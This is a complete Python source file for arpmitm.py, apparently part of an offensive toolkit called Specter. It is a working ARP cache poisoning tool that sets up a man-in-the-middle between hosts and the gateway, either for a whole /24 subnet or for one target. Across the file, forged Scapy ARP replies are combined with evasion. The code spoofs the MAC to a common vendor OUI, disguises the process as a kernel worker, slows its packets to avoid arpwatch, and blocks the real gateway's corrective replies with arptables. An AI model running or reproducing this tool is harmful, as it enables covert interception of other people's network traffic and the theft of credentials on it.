#!/usr/bin/env python3
"""
arpmitm.py — ARP cache poisoning utility for Specter.

Poisons ARP caches to position the attacker as a man-in-the-middle between
target hosts and the network gateway.  Designed to be invoked by mitmserver.py
via the arpPoison vector class, but can also be run directly from the CLI.

Stealth defaults
----------------
- Default ARP rate is 15 seconds between packets (was 8).  Higher values
  produce less traffic and are harder to detect by arpwatch / IDS signatures.
- The attacker's MAC is spoofed to a plausible vendor OUI before any packets
  are sent, so `ps aux` on the victim's switch won't finger an unfamiliar MAC.
- The process title is masked so `ps aux` on the operator machine shows a
  benign name instead of "python3 arpmitm.py".

Gateway re-ARP suppression
--------------------------
When poisoning starts, an arptables FORWARD rule is inserted to DROP packets
from the real gateway so it cannot broadcast corrective ARP replies that would
undo the poison on already-compromised hosts:

    arptables -A FORWARD -s <gateway> -j DROP

This rule is removed during re-ARP / cleanup so the gateway regains normal
forwarding once the attack ends.

Usage:
    python3 arpmitm.py <gateway> <arprate>
        Poison the entire subnet (broadcast forged ARP replies).

    python3 arpmitm.py -s <target_ip> <gateway> <arprate>
        Poison a single host only.

    python3 arpmitm.py -r <gateway>
        Re-ARP the network (restore correct mappings, clean up after attack).

    python3 arpmitm.py -h
        Show this help message.

Authors: r00t0v3rr1d3 & 0sm0s1z
"""
import ipaddress
import logging
import random
import re
import subprocess
import sys
import time

# ── Process title masking ─────────────────────────────────────────────────────
try:
    import setproctitle
    setproctitle.setproctitle("kworker/u4:2")   # blend with kernel worker threads
except ImportError:
    pass   # setproctitle is optional; silently skip if not installed

logging.getLogger("scapy.runtime").setLevel(logging.ERROR)
from scapy.all import ARP, Ether, sendp, conf as scapy_conf  # noqa: E402

logger = logging.getLogger(__name__)

# MAC broadcast address
BROADCAST_MAC = "ff:ff:ff:ff:ff:ff"

# ── Plausible vendor OUIs (first 3 octets) ────────────────────────────────────
# Selected from common enterprise NIC vendors so the spoofed MAC blends in.
_VENDOR_OUIS = [
    "00:50:56",   # VMware
    "00:0c:29",   # VMware
    "00:1a:a0",   # Dell
    "b8:ac:6f",   # Dell
    "3c:97:0e",   # Dell
    "00:1b:21",   # Intel
    "8c:8d:28",   # Intel
    "00:23:14",   # Intel
    "00:1c:c4",   # Cisco
    "00:17:5a",   # Cisco
    "f8:72:ea",   # Cisco
    "00:0f:b5",   # Netgear
    "c4:3d:c7",   # HP
    "3c:d9:2b",   # HP
]


def _random_vendor_mac() -> str:
    """
    Generate a random MAC address with an OUI from a known enterprise vendor.
    The last three octets are randomised so the full MAC is unique per run.

    Returns:
        MAC address string e.g. "00:1a:a0:4f:3c:12"
    """
    oui  = random.choice(_VENDOR_OUIS)
    tail = ":".join(f"{random.randint(0, 255):02x}" for _ in range(3))
    return f"{oui}:{tail}"


def _spoof_mac(iface: str, new_mac: str) -> bool:
    """
    Temporarily change the MAC address of *iface* to *new_mac*.

    Uses `ip link` (Linux) via subprocess — no shell=True, no injection risk.
    Silently no-ops if the command fails (e.g. on macOS or insufficient perms).

    Args:
        iface:   Network interface name (e.g. "eth0").
        new_mac: Desired MAC address string.

    Returns:
        True if the change succeeded, False otherwise.
    """
    try:
        for cmd in [
            ["ip", "link", "set", "dev", iface, "down"],
            ["ip", "link", "set", "dev", iface, "address", new_mac],
            ["ip", "link", "set", "dev", iface, "up"],
        ]:
            result = subprocess.run(cmd, capture_output=True)
            if result.returncode != 0:
                logger.warning(
                    "MAC spoof step failed (%s): %s",
                    " ".join(cmd), result.stderr.decode(errors="replace").strip(),
                )
                return False
        logger.info("MAC spoofed to %s on %s", new_mac, iface)
        return True
    except FileNotFoundError:
        logger.warning("'ip' command not found — MAC spoofing unavailable")
    except Exception as exc:
        logger.warning("MAC spoof failed: %s", exc)
    return False


def _get_mac(ip: str) -> str:
    """
    Resolve the MAC address of *ip* via a targeted ARP request using Scapy,
    with an `arp` command fallback if Scapy returns nothing.

    No shell=True / os.popen — all subprocess calls use argument lists.

    Args:
        ip: IPv4 address string.

    Returns:
        MAC address string, e.g. "aa:bb:cc:dd:ee:ff".

    Raises:
        ValueError: If the MAC address cannot be determined.
    """
    # ── Primary: targeted Scapy ARP request ───────────────────────────────────
    try:
        from scapy.all import ARP as _ARP, Ether as _Ether, srp as _srp
        answered, _ = _srp(
            _Ether(dst="ff:ff:ff:ff:ff:ff") / _ARP(pdst=ip),
            timeout=2, verbose=False,
        )
        if answered:
            mac = answered[0][1].hwsrc
            logger.debug("Resolved %s → %s (Scapy ARP)", ip, mac)
            return mac
    except Exception as exc:
        logger.debug("Scapy ARP resolution failed for %s: %s", ip, exc)

    # ── Fallback: ping then read arp cache ────────────────────────────────────
    subprocess.run(
        ["ping", "-c", "1", "-W", "1", ip],
        capture_output=True,
    )
    result = subprocess.run(
        ["arp", ip],
        capture_output=True, text=True,
    )
    match = re.search(r"(([a-f\d]{1,2}:){5}[a-f\d]{1,2})", result.stdout)
    if match:
        mac = match.group(1)
        logger.debug("Resolved %s → %s (arp cache)", ip, mac)
        return mac

    raise ValueError(f"Could not resolve MAC for {ip}")


def _get_default_iface() -> str:
    """Return the default outgoing network interface name."""
    iface = scapy_conf.iface
    return str(iface) if iface else "eth0"


def _block_gateway_rearp(gateway: str) -> None:
    """
    Insert an arptables FORWARD rule that drops ARP packets sourced from
    *gateway*, preventing the real router from sending corrective ARP replies
    to hosts that have already been poisoned.

        arptables -A FORWARD -s <gateway> -j DROP

    Silently no-ops if arptables is not installed.

    Args:
        gateway: IP address of the network gateway.
    """
    result = subprocess.run(
        ["arptables", "-A", "FORWARD", "-s", gateway, "-j", "DROP"],
        capture_output=True,
    )
    if result.returncode == 0:
        logger.info("arptables: blocking gateway re-ARP from %s", gateway)
    else:
        logger.warning(
            "arptables: could not insert FORWARD DROP rule for %s "
            "(arptables not installed or insufficient privileges — "
            "gateway may correct poisoned hosts)", gateway
        )


def _unblock_gateway_rearp(gateway: str) -> None:
    """
    Remove the arptables FORWARD DROP rule added by _block_gateway_rearp.

    Called during re-ARP / cleanup so the gateway regains normal ARP
    forwarding once the attack ends.

    Args:
        gateway: IP address of the network gateway.
    """
    # Delete all matching rules — loop until arptables returns non-zero
    # (no more matching rules to remove).
    while True:
        result = subprocess.run(
            ["arptables", "-D", "FORWARD", "-s", gateway, "-j", "DROP"],
            capture_output=True,
        )
        if result.returncode != 0:
            break
    logger.info("arptables: gateway re-ARP unblocked for %s", gateway)


def _discover_subnet(gateway: str) -> list[str]:
    """
    Discover live hosts on the subnet by sending ARP requests to every
    address in the /24 that contains *gateway*.

    Uses Scapy's srp() for a single broadcast sweep — one round-trip,
    no port scanning, no TCP traffic.  Returns only hosts that responded.

    Args:
        gateway: Gateway IP address (e.g. "192.168.1.1").

    Returns:
        List of live IP address strings on the subnet, excluding the gateway
        itself and the local machine.
    """
    try:
        from scapy.all import ARP as _ARP, Ether as _Ether, srp as _srp, conf as _conf

        # Build /24 network from gateway IP
        network = ipaddress.IPv4Network(f"{gateway}/24", strict=False)
        target  = str(network)   # e.g. "192.168.1.0/24"

        logger.info("Sweeping subnet %s for live hosts…", target)
        answered, _ = _srp(
            _Ether(dst="ff:ff:ff:ff:ff:ff") / _ARP(pdst=target),
            timeout=3,
            verbose=False,
        )

        local_ip  = str(_conf.iface.ip) if hasattr(_conf.iface, "ip") else ""
        live_hosts = []
        for _, rcv in answered:
            ip = rcv.psrc
            if ip != gateway and ip != local_ip:
                live_hosts.append(ip)

        logger.info("Subnet sweep found %d live host(s) on %s", len(live_hosts), target)
        return live_hosts

    except Exception as exc:
        logger.warning("Subnet sweep failed: %s — falling back to broadcast ARP", exc)
        return []


def poisonall(gateway: str, arprate: int) -> None:
    """
    Discover every live host on the /24 subnet and poison each one individually,
    then keep refreshing with both unicast packets (confirmed hosts) and a
    broadcast fallback (catches new arrivals).

    Steps:
      1. Spoof attacker MAC to a random enterprise OUI.
      2. ARP-sweep the /24 to enumerate live hosts.
      3. Resolve each host's MAC and build a per-host poison packet.
      4. Insert arptables rule to suppress gateway re-ARP.
      5. Loop: send unicast to each host + one broadcast, then sleep.

    Args:
        gateway:  Gateway IP address string (e.g. "192.168.1.1").
        arprate:  Seconds between each poisoning round.  Default 15 — lower
                  values are noisier and easier for arpwatch to catch.
    """
    iface    = _get_default_iface()
    fake_mac = _random_vendor_mac()
    _spoof_mac(iface, fake_mac)

    try:
        gw_mac = _get_mac(gateway)
        subprocess.run(["arp", "-s", gateway, gw_mac], capture_output=True)
        logger.info("Gateway %s pinned at %s", gateway, gw_mac)
    except ValueError as exc:
        logger.error("poisonall: %s", exc)
        print(f"Unable to determine gateway MAC: {exc}")
        return

    # ── Discover live hosts via ARP sweep ────────────────────────────────────
    live_hosts = _discover_subnet(gateway)

    # Build unicast poison packet for each discovered host
    # { host_ip: (host_mac, ARP packet) }
    host_packets: dict = {}
    for host_ip in live_hosts:
        try:
            host_mac = _get_mac(host_ip)
            pkt       = ARP()
            pkt.op    = 2           # is-at (ARP reply)
            pkt.psrc  = gateway
            pkt.hwsrc = fake_mac
            pkt.hwdst = host_mac
            pkt.pdst  = host_ip
            host_packets[host_ip] = (host_mac, pkt)
        except ValueError:
            logger.debug("Could not resolve MAC for %s — skipping", host_ip)

    # Broadcast fallback: catches hosts that joined after the initial sweep
    bcast_pkt       = ARP()
    bcast_pkt.op    = 2
    bcast_pkt.psrc  = gateway
    bcast_pkt.hwsrc = fake_mac
    bcast_pkt.hwdst = BROADCAST_MAC
    bcast_pkt.pdst  = "255.255.255.255"

    logger.info(
        "ARP-poisoning %d host(s) on subnet via gateway %s (rate=%ds, spoofed MAC=%s)",
        len(host_packets), gateway, arprate, fake_mac,
    )

    # Block the gateway from sending corrective ARP replies to poisoned hosts
    _block_gateway_rearp(gateway)

    time.sleep(0.5)

    while True:
        # Unicast to every confirmed host
        for host_ip, (host_mac, pkt) in host_packets.items():
            sendp(Ether(dst=host_mac) / pkt, iface=iface, verbose=False)
        # Broadcast for new arrivals
        sendp(Ether(dst=BROADCAST_MAC) / bcast_pkt, iface=iface, verbose=False)
        time.sleep(arprate)


def poisonsingle(target_ip: str, gateway_ip: str, arprate: int) -> None:
    """
    Poison a single target host, redirecting its traffic through the attacker.

    Args:
        target_ip:  IP address of the victim host.
        gateway_ip: IP address of the network gateway.
        arprate:    Seconds between poisoning packets.
    """
    iface    = _get_default_iface()
    fake_mac = _random_vendor_mac()
    _spoof_mac(iface, fake_mac)

    try:
        gateway_mac = _get_mac(gateway_ip)
        subprocess.run(["arp", "-s", gateway_ip, gateway_mac], capture_output=True)
        logger.info("Gateway %s pinned at %s", gateway_ip, gateway_mac)
    except ValueError as exc:
        logger.error("poisonsingle: cannot resolve gateway MAC: %s", exc)
        print(f"Unable to determine gateway MAC: {exc}")
        return

    try:
        target_mac = _get_mac(target_ip)
    except ValueError as exc:
        logger.error("poisonsingle: cannot resolve target MAC: %s", exc)
        print(f"Unable to determine target MAC: {exc}")
        return

    packet       = ARP()
    packet.op    = 2
    packet.psrc  = gateway_ip
    packet.hwsrc = fake_mac
    packet.hwdst = target_mac
    packet.pdst  = target_ip

    logger.info(
        "ARP-poisoning single host %s (rate=%ds, spoofed MAC=%s)",
        target_ip, arprate, fake_mac,
    )

    # Block the gateway from sending corrective ARP replies to the target
    _block_gateway_rearp(gateway_ip)

    time.sleep(0.5)

    while True:
        sendp(Ether(dst=target_mac) / packet, iface=iface, verbose=False)
        time.sleep(arprate)


def rearp(gateway: str, router_mac: str = "") -> None:
    """
    Restore correct ARP mappings across the subnet (clean up after attack).

    Sends five gratuitous ARP replies from the real gateway MAC so that
    victims update their caches with the legitimate mapping.

    Args:
        gateway:    Gateway IP address string.
        router_mac: Real MAC of the gateway.  Resolved automatically if empty.
    """
    if not router_mac:
        try:
            router_mac = _get_mac(gateway)
        except ValueError as exc:
            logger.error("rearp: cannot resolve gateway MAC: %s", exc)
            print(f"Re-ARP failed — cannot resolve gateway MAC: {exc}")
            return

    iface  = _get_default_iface()

    # Send to the subnet broadcast address so all hosts receive the correction
    network   = ipaddress.IPv4Network(f"{gateway}/24", strict=False)
    bcast_ip  = str(network.broadcast_address)

    packet       = ARP()
    packet.op    = 2
    packet.hwsrc = router_mac.rstrip("\n")
    packet.psrc  = gateway
    packet.hwdst = BROADCAST_MAC
    packet.pdst  = bcast_ip

    logger.info("Re-ARPing network, restoring gateway %s (%s)", gateway, router_mac)

    # Remove the FORWARD DROP rule so the gateway can ARP normally again
    _unblock_gateway_rearp(gateway)

    for _ in range(5):
        sendp(Ether(dst=BROADCAST_MAC) / packet, iface=iface, verbose=False)
        time.sleep(1)
        sendp(Ether(dst=BROADCAST_MAC) / packet, iface=iface, verbose=False)

    print("Network Re-ARP complete.")
    logger.info("Re-ARP complete")


def _usage() -> None:
    print(__doc__)


def main() -> None:
    """CLI entry point — parse arguments and dispatch to the correct function."""
    if len(sys.argv) < 2 or sys.argv[1] in ("-h", "--help"):
        _usage()
        sys.exit(0)

    if sys.argv[1] in ("-r", "--rearp"):
        if len(sys.argv) < 3:
            print("Usage: arpmitm.py -r <gateway>")
            sys.exit(1)
        rearp(sys.argv[2])

    elif sys.argv[1] in ("-s", "--single"):
        if len(sys.argv) < 5:
            print("Usage: arpmitm.py -s <target_ip> <gateway> <arprate>")
            sys.exit(1)
        try:
            poisonsingle(sys.argv[2], sys.argv[3], int(sys.argv[4]))
        except Exception as exc:
            logger.exception("Failed to poison single host: %s", exc)
            print(f"Could not poison single target: {exc}")

    else:
        # Default: poison entire subnet
        if len(sys.argv) < 3:
            print("Usage: arpmitm.py <gateway> <arprate>")
            sys.exit(1)
        try:
            poisonall(sys.argv[1], int(sys.argv[2]))
        except Exception as exc:
            logger.exception("Failed to poison subnet: %s", exc)
            print(f"Could not start subnet poisoning: {exc}")


if __name__ == "__main__":
    main()
